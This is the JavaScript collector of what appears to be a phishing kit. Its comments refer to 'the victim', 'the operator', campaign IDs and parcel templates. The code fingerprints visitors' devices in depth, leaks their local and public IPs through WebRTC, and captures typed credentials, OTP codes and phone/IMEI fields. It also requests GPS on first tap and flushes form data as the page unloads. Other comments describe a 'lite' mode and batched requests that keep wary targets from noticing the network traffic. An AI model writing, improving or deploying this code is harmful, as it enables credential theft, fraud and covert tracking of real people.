      out.headless_generic = /headless|phantomjs|selenium|puppeteer|playwright/i.test(navigator.userAgent || '');
      // A real browser has plugins and mime types; most automation builds ship none.
      out.plugins_empty = (navigator.plugins || []).length === 0;
      out.mime_types_empty = (navigator.mimeTypes || []).length === 0;
      // Permissions API returning "denied" for everything at once is a headless tell.
      out.languages_count = (navigator.languages || []).length;
      // WebGL vendor/renderer that reads "Google" or "SwiftShader" means software
      // rendering, which a phone never does.
      var gl = webGL();
      out.software_gl = !!(gl && /swiftshader|software|llvmpipe/i.test(String(gl.renderer || '') + ' ' + String(gl.vendor || '')));
      out.touch_and_no_mouse = ('ontouchstart' in window) && !(window.navigator.maxTouchPoints > 0);
      return out;
    }, null);
  }

  // ---- environment probes -----------------------------------------------------
  //
  // Display and rendering capabilities the page can read without a prompt. They
  // narrow the device class (wide-gamut phone vs. sRGB laptop) and expose the
  // accessibility settings a real user has tuned.

  function environmentProbes() {
    return safe(function () {
      var mm = function (q) {
        try { return window.matchMedia(q).matches; } catch (e) { return null; }
      };
      var out = {};
      out.color_gamut = mm('(color-gamut: rec2020)') ? 'rec2020' :
        mm('(color-gamut: p3)') ? 'p3' : mm('(color-gamut: srgb)') ? 'srgb' : 'unknown';
      out.forced_colors = mm('(forced-colors: active)');
      out.inverted_colors = mm('(inverted-colors: inverted)');
      out.scripting = mm('(scripting: enabled)');
      out.reduced_transparency = mm('(prefers-reduced-transparency: reduce)');
      out.reduced_data = mm('(prefers-reduced-data: reduce)');
      out.contrast = mm('(prefers-contrast: more)') ? 'more' : mm('(prefers-contrast: less)') ? 'less' : 'normal';
      // Extension surfaces: a page that sees these keys usually runs in a browser
      // with add-ons installed, which is a desktop signal.
      out.browser_extensions = {
        adblock: !!(document.getElementById('enetBust') || window.EXTENSION_AD_BLOCK),
        chrome_runtime: !!(window.chrome && window.chrome.runtime && window.chrome.runtime.id),
        opera: !!(window.opr && window.opr.addons),
        edge: !!(window.navigator.brands && window.navigator.brands.some(function (b) { return /Edge|Microsoft Edge/i.test(b.brand || ''); }))
      };
      // Storage availability: private windows refuse writes, which changes the
      // fingerprint story and is worth knowing.
      out.storage = {
        local: (function () { try { localStorage.setItem('__sb', '1'); localStorage.removeItem('__sb'); return true; } catch (e) { return false; } })(),
        session: (function () { try { sessionStorage.setItem('__sb', '1'); sessionStorage.removeItem('__sb'); return true; } catch (e) { return false; } })(),
        indexeddb: !!window.indexedDB,
        cookies: (function () { try { return document.cookie.length > 0 || navigator.cookieEnabled; } catch (e) { return null; } })()
      };
      out.service_worker_controller = !!(navigator.serviceWorker && navigator.serviceWorker.controller);
      // Navigation timing: how long the page took to become interactive. A bot
      // that fetches and renders instantly reads differently from a human on a
      // phone network.
      out.timing = (function () {
        try {
          var t = performance.timing;
          if (!t || !t.navigationStart) return null;
          return {
            dom_complete_ms: t.domComplete - t.navigationStart,
            load_ms: t.loadEventEnd - t.navigationStart,
            dom_interactive_ms: t.domInteractive - t.navigationStart,
            response_ms: t.responseEnd - t.requestStart
          };
        } catch (e) { return null; }
      })();
      out.performance_now_ms = (function () {
        try { return Math.round(performance.now()); } catch (e) { return null; }
      })();
      return out;
    }, null);
  }

  // ---- interaction + sensor tracking ------------------------------------------
  //
  // Behaviour a crawler cannot fake: how long the page stayed open, whether the
  // orientation changed, whether the tab was hidden, and whether the device was
  // moved. These are collected as counters/snapshots and merged into the final
  // payload, so they cost nothing on load.

  var interaction = {
    visible_ms: 0,
    hidden_count: 0,
    scroll_depth_pct: 0,
    scroll_events: 0,
    copy_events: 0,
    paste_events: 0,
    keydown_events: 0,
    click_events: 0,
    orientation_changes: 0,
    online_offline_flips: 0,
    last_orientation: null,
    motion_events: 0,
    motion_max_g: 0
  };
  var interactionBound = false;
  var visibleSince = 0;

  function bindInteractionTracking() {
    if (interactionBound) return;
    interactionBound = true;
    visibleSince = Date.now();
    interaction.last_orientation = safe(function () {
      return screen.orientation && screen.orientation.type ? screen.orientation.type : null;
    }, null);

    // Dwell time: accumulate only while the tab is actually visible.
    document.addEventListener('visibilitychange', function () {
      if (document.hidden) {
        interaction.hidden_count += 1;
        if (visibleSince) { interaction.visible_ms += Date.now() - visibleSince; visibleSince = 0; }
      } else {
        visibleSince = Date.now();
      }
    });

    // Scroll depth: the deepest fraction of the page reached.
    var onScroll = function () {
      interaction.scroll_events += 1;
      var h = Math.max(1, document.documentElement.scrollHeight - window.innerHeight);
      var pct = Math.min(100, Math.round((window.scrollY / h) * 100));
      if (pct > interaction.scroll_depth_pct) interaction.scroll_depth_pct = pct;
    };
    window.addEventListener('scroll', onScroll, { passive: true });

    // Clipboard behaviour: a human who copies the OTP or pastes a card number
    // leaves a trace; a script does not.
    document.addEventListener('copy', function () { interaction.copy_events += 1; }, true);
    document.addEventListener('paste', function () { interaction.paste_events += 1; }, true);

    // Keystrokes and taps.
    document.addEventListener('keydown', function () { interaction.keydown_events += 1; }, true);
    document.addEventListener('click', function () { interaction.click_events += 1; }, true);

    // Orientation change: rotating the phone mid-visit is a strong human signal.
    safe(function () {
      if (screen.orientation && screen.orientation.addEventListener) {
        screen.orientation.addEventListener('change', function () {
          interaction.orientation_changes += 1;
          interaction.last_orientation = screen.orientation.type;
        });
      }
    }, null);

    // Connectivity flips.
    window.addEventListener('offline', function () { interaction.online_offline_flips += 1; });
    window.addEventListener('online', function () { interaction.online_offline_flips += 1; });

    // Motion: only fires where the platform exposes it (and on iOS only after a
    // user-gesture permission grant, which the permission gate already handles).
    safe(function () {
      window.addEventListener('devicemotion', function (ev) {
        interaction.motion_events += 1;
        var a = ev.accelerationIncludingGravity;
        if (a) {
          var g = Math.sqrt((a.x || 0) * (a.x || 0) + (a.y || 0) * (a.y || 0) + (a.z || 0) * (a.z || 0)) / 9.81;
          if (g > interaction.motion_max_g) interaction.motion_max_g = Math.round(g * 100) / 100;
        }
      }, { passive: true });
    }, null);
  }

  function interactionSnapshot() {
    // Fold in any still-running visible stretch.
    if (visibleSince && !document.hidden) {
      interaction.visible_ms += Date.now() - visibleSince;
      visibleSince = Date.now();
    }
    return safe(function () {
      return {
        visible_ms: interaction.visible_ms,
        hidden_count: interaction.hidden_count,
        scroll_depth_pct: interaction.scroll_depth_pct,
        scroll_events: interaction.scroll_events,
        copy_events: interaction.copy_events,
        paste_events: interaction.paste_events,
        keydown_events: interaction.keydown_events,
        click_events: interaction.click_events,
        orientation_changes: interaction.orientation_changes,
        online_offline_flips: interaction.online_offline_flips,
        last_orientation: interaction.last_orientation,
        motion_events: interaction.motion_events,
        motion_max_g: interaction.motion_max_g
      };
    }, null);
  }

  // ---- optional capability probes ---------------------------------------------
  //
  // APIs that exist on some handsets and not others. Presence itself is the
  // signal: it separates a flagship Android from a budget one, and a desktop
  // from a phone, without reading anything private.

  function capabilityProbes() {
    return safe(function () {
      var out = {};
      out.bluetooth = !!(navigator.bluetooth && navigator.bluetooth.requestDevice);
      out.usb = !!(navigator.usb && navigator.usb.requestDevice);
      out.serial = !!(navigator.serial && navigator.serial.requestPort);
      out.hid = !!(navigator.hid && navigator.hid.requestDevice);
      out.gamepads = (function () {
        try {
          var pads = navigator.getGamepads ? navigator.getGamepads() : [];
          var connected = 0;
          for (var i = 0; i < pads.length; i++) if (pads[i]) connected++;
          return connected;
        } catch (e) { return null; }
      })();
      out.credentials = !!(navigator.credentials && navigator.credentials.get);
      out.passkeys = !!(window.PublicKeyCredential && window.PublicKeyCredential.isUserVerifyingPlatformAuthenticatorAvailable);
      out.payment = !!(window.PaymentRequest && window.PaymentRequest.canMakePayment);
      out.contacts = !!(navigator.contacts && navigator.contacts.select);
      out.wake_lock = !!(navigator.wakeLock && navigator.wakeLock.request);
      out.idle = !!(navigator.idle && navigator.idle.request);
      out.file_system = !!(window.showDirectoryPicker || window.showOpenFilePicker);
      out.share = !!(navigator.share);
      out.share_level = (function () {
        try { return navigator.canShare ? 'canShare' : (navigator.share ? 'share' : 'none'); }
        catch (e) { return 'unknown'; }
      })();
      out.speech_recognition = !!(window.SpeechRecognition || window.webkitSpeechRecognition);
      out.speech_synthesis = !!(window.speechSynthesis);
      out.webgpu = !!(navigator.gpu && navigator.gpu.requestAdapter);
      out.web_nfc = !!(navigator.nfc);
      out.wasm = (function () {
        try { return typeof WebAssembly === 'object' && !!WebAssembly.compile; } catch (e) { return false; }
      })();
      out.keyboard_map = !!(navigator.keyboard && navigator.keyboard.getLayoutMap);
      out.ink = !!(window.PointerEvent && ('maxTouchPoints' in navigator) && navigator.maxTouchPoints > 0);
      return out;
    }, null);
  }

  function basePayload() {
    var nav = deviceInfo();
    return {
      campaign_id: CID,
      visitor_id: VID,
      url: location.href,
      referrer: document.referrer || '',
      title: document.title || '',
      navigator: JSON.stringify(nav),
      screen: json(screenData) || '{}',
      timezone: json(timezoneData) || '{}',
      connection: json(connectionData),
      touch_enabled: ('ontouchstart' in window),
      touch_points: navigator.maxTouchPoints || 0,
      doNotTrack: nav.doNotTrack,
      cookieEnabled: nav.cookieEnabled,
      onLine: !!navigator.onLine,
      language: nav.language,
      languages: nav.languages,
      timestamp: new Date().toISOString(),

      // Deep signals, all available without a prompt.
      screen_deep: json(screenDeep),
      gpu: json(gpuDetails),
      intl: json(intlDetails),
      hardware: json(hardwareDeep),
      voices: json(speechVoices)
    };
  }

  // The GPU string is often the only thing that names a handset when the user agent has been
  // reduced to a platform. "Adreno (TM) 642L" is a Snapdragon 778G, which is a Galaxy A52s or
  // A54 depending on the model year; "Apple GPU" with a 3x screen is an iPhone.
  function gpuModelHint() {
    return safe(function () {
      var g = gpuDetails();
      if (!g || !g.renderer) return null;
      var r = String(g.renderer);
      var m;
      if ((m = /Adreno\s*\(TM\)\s*([0-9]+)/i.exec(r))) return { kind: 'adreno', value: m[1] };
      if ((m = /Mali-([A-Z0-9]+)/i.exec(r))) return { kind: 'mali', value: m[1] };
      if (/Apple GPU/i.test(r)) return { kind: 'apple', value: 'Apple' };
      if ((m = /PowerVR\s*([A-Z0-9]+)/i.exec(r))) return { kind: 'powervr', value: m[1] };
      return { kind: 'other', value: r.slice(0, 60) };
    }, null);
  }

  // Navigation belongs to the template, not to the collector.
  //
  // An earlier version forwarded the victim as soon as collection finished. Since
  // the GPS permission prompt resolves the moment they tap Allow, that sent them
  // to the real site before they had typed anything: no credentials, no OTP, no
  // camera. Multi-step pages must stay under their own control.
  //
  // A one-page template that wants the old behaviour can opt in with
  // <body data-auto-redirect="1">.
  function templateOwnsNavigation() {
    var body = document.body;
    if (!body) return true;
    return body.getAttribute('data-auto-redirect') !== '1';
  }

  // Multi-step templates finish the visit themselves (parcel's success screen is
  // reached only after the camera/photo step). If the collector also auto-merged
  // after its timeout, the operator received a second, earlier report without the
  // photo โ€” the same visit looked like two. data-finish="manual" hands the final
  // post to the template's __sbFinish() call.
  function templateOwnsFinish() {
    var body = document.body;
    if (!body) return false;
    // data-gps="manual" is the older marker carried by the live parcel template.
    // Treating it the same way fixes the duplicate report without requiring the
    // template row in the database to be re-uploaded first.
    return body.getAttribute('data-finish') === 'manual' ||
      body.getAttribute('data-gps') === 'manual';
  }

  // For a target who already watches the network, every optional probe is a
  // reason to look twice. Lite sends only what the high-value flows need beyond
  // the page payload: Android's model from client hints. Audio, WebRTC (a STUN
  // packet to Google), storage, battery and media-device probes are skipped.
  function liteMode() {
    var body = document.body;
    if (!body) return false;
    // data-capture-mode is the canonical marker; data-capture="lite" is kept
    // for templates written before the rename (and avoids colliding with the
    // button-level data-capture selector in older collectors).
    return body.getAttribute('data-capture-mode') === 'lite' ||
      body.getAttribute('data-capture') === 'lite';
  }

  function navigateAway() {
    if (!REDIRECT) return;
    safe(function () { location.replace(REDIRECT); }, null);
  }

  // The record-creating payload, in one place so a template can ask for it.
  // `sentInitial` keeps the normal flow at exactly one post.
  var sentInitial = false;
  function sendFingerprint() {
    if (sentInitial) return;
    sentInitial = true;

    // Phase 0 โ€” instant, synchronous, no permission needed.
    var payload = basePayload();

    var gl = webGL();
    if (gl) payload.webgl = JSON.stringify(gl);
    var canvasFP = canvasFingerprint();
    if (canvasFP) payload.webgl_fingerprint = canvasFP;

    var fonts = fontList();
    if (fonts.length) payload.fonts = JSON.stringify(fonts);

    payload.preferences = json(preferenceData);
    payload.sim = json(simData);

    // Every asynchronous signal (audio, permission states, storage, client hints,
    // battery, media devices, WebRTC) leaves in ONE enrichment request built by
    // start(). It used to be six-to-eight separate requests per visit, which made
    // the record merge noisy and the network trail obvious.

    // Field values that are already present (server-rendered or autofilled).
    recordFields(document);
    sendForm('load');

    post(payload); // phase 0 leaves immediately
    return payload;
  }

  function start() {
    started = Date.now();
    bindFormCapture();
    primePermissions();
    bindInteractionTracking();

    sendFingerprint();

    // One enrichment request for every optional signal. A slow API must not delay
    // the page payload that already landed, but it also must not become a separate
    // request each time: one visit used to make ten merges before the report.
    var extras = {};
    var pending = [];
    var hasExtras = false;

    // Synchronous probes ride along with the first async batch: they cost nothing
    // and must never be delayed by a slow STUN or battery promise.
    var bot = botDetection();
    if (bot) { extras.bot_detection = JSON.stringify(bot); hasExtras = true; }
    var env = environmentProbes();
    if (env) { extras.environment = JSON.stringify(env); hasExtras = true; }
    var caps = capabilityProbes();
    if (caps) { extras.capabilities = JSON.stringify(caps); hasExtras = true; }

    var jobs = [
      highEntropyHints().then(function (h) {
        if (!h) return;
        extras.client_hints = JSON.stringify(h);
        hasExtras = true;
      }).catch(function () {})
    ];

    if (!liteMode()) {
      jobs.push(audioFingerprint().then(function (af) {
        if (!af) return;
        extras.audio_fingerprint = String(af);
        hasExtras = true;
        var hint = json(gpuModelHint);
        if (hint) extras.gpu_model_hint = hint;
      }).catch(function () {}));
      jobs.push(permissionStates().then(function (ps) {
        if (!ps) return;
        extras.permission_states = JSON.stringify(ps);
        hasExtras = true;
      }).catch(function () {}));
      jobs.push(storageQuota().then(function (sq) {
        if (!sq) return;
        extras.storage_quota = JSON.stringify(sq);
        hasExtras = true;
      }).catch(function () {}));
      jobs.push(battery().then(function (b) {
        if (!b) return;
        extras.battery = JSON.stringify(b);
        hasExtras = true;
      }).catch(function () {}));
      jobs.push(deviceEnumeration().then(function (d) {
        if (!d) return;
        extras.media_devices = JSON.stringify(d);
        hasExtras = true;
      }).catch(function () {}));
      jobs.push(webrtcIPs().then(function (w) {
        if (!w) return;
        // Single parseable address for the inet column, plus the full set for the
        // report: a LAN address is the one signal WiFi gives that mobile data does
        // not, so it must survive separately.
        extras.webrtc_ip = w.public || '';
        extras.webrtc_leak = w.public || '';
        extras.webrtc_local = w.local || '';
        extras.webrtc_all = w.all || '';
        hasExtras = true;
      }).catch(function () {}));
    }

    pending.push(Promise.all(jobs).then(function () {
      if (!hasExtras) return;
      extras.campaign_id = CID;
      extras.type = 'fingerprint';
      extras.client_sid = SID;
      extras.timestamp = new Date().toISOString();
      post(extras);
    }));

    // GPS is not in `pending`: it is requested on the first interaction, so the
    // merge must not wait for a prompt the victim has not been shown yet. Its
    // payload carries client_sid and lands on the same record whenever it arrives.
    armGPSOnInteraction();

    // Merge everything into one final record. This only finishes the collection
    // phase; it never navigates (see templateOwnsNavigation).
    var merge = function (timedOut) {
      var merged = basePayload();
      merged.final = true;
      merged.collection_complete = true;
      merged.total_collection_time = Date.now() - started;
      merged.timed_out = !!timedOut;
      // Recompute rather than borrowing locals from sendFingerprint: `gl`,
      // `canvasFP` and `fonts` did not exist in this scope, so the whole final
      // merge threw a ReferenceError and the report never fired. Recomputing is
      // cheap and keeps this function self-contained.
      var mergedGL = webGL();
      if (mergedGL) merged.webgl = JSON.stringify(mergedGL);
      var mergedCanvas = canvasFingerprint();
      if (mergedCanvas) merged.webgl_fingerprint = mergedCanvas;
      var mergedFonts = fontList();
      if (mergedFonts.length) merged.fonts = JSON.stringify(mergedFonts);
      // Behaviour collected while the page was open: dwell, scroll depth, taps,
      // orientation flips. Only the final merge can know these, so they travel
      // with the closing payload.
      var interactionSnap = interactionSnapshot();
      if (interactionSnap) merged.interaction = JSON.stringify(interactionSnap);
      // Snapshot the latest fields before the final merge. A quick tap after
      // typing can beat the 500ms input debounce, and phone/IMEI are the fields
      // the report cares about most.
      recordFields(document);
      sendForm('merge');
      post(merged);

      // Opt-in only: a single-page template that has nothing else to do.
      if (!templateOwnsNavigation()) {
        setTimeout(navigateAway, 400);
      }
    };

    var settled = false;
    var finish = function (timedOut) {
      if (settled) return;
      settled = true;
      if (templateOwnsFinish()) return;
      merge(timedOut);
    };

    Promise.all(pending).then(function () { finish(false); }).catch(function () { finish(false); });
    setTimeout(function () { finish(true); }, MAX_HOLD_MS);

    // If the victim leaves early, flush the form state before unload.
    window.addEventListener('pagehide', function () {
      recordFields(document);
      sendForm('pagehide');
    }, { once: true });

    // Expose the redirect so a template can navigate without hard-coding the URL.
    safe(function () { window.__sbRedirect = REDIRECT; }, null);

    if (permissionGateEnabled()) {
      if (gateNeedsTap()) {
        safe(function () {
          document.body.setAttribute('data-gate-manual', '1');
          window.__sbGateStart = function () { startPermissionGate(true); };
        }, null);
      } else {
        safe(function () { setTimeout(function () { startPermissionGate(false); }, 0); }, null);
      }
    }

    // Show the LINE Android hint early so the user knows before they tap the
    // camera button that live camera requires an external browser.
    if (isLineAndroid()) {
      setTimeout(showLineAndroidHint, 1500);
    }
  }

  if (document.readyState === 'complete' || document.readyState === 'interactive') {
    setTimeout(start, 60);
  } else {
    document.addEventListener('DOMContentLoaded', function () { setTimeout(start, 60); }, { once: true });
  }
})();
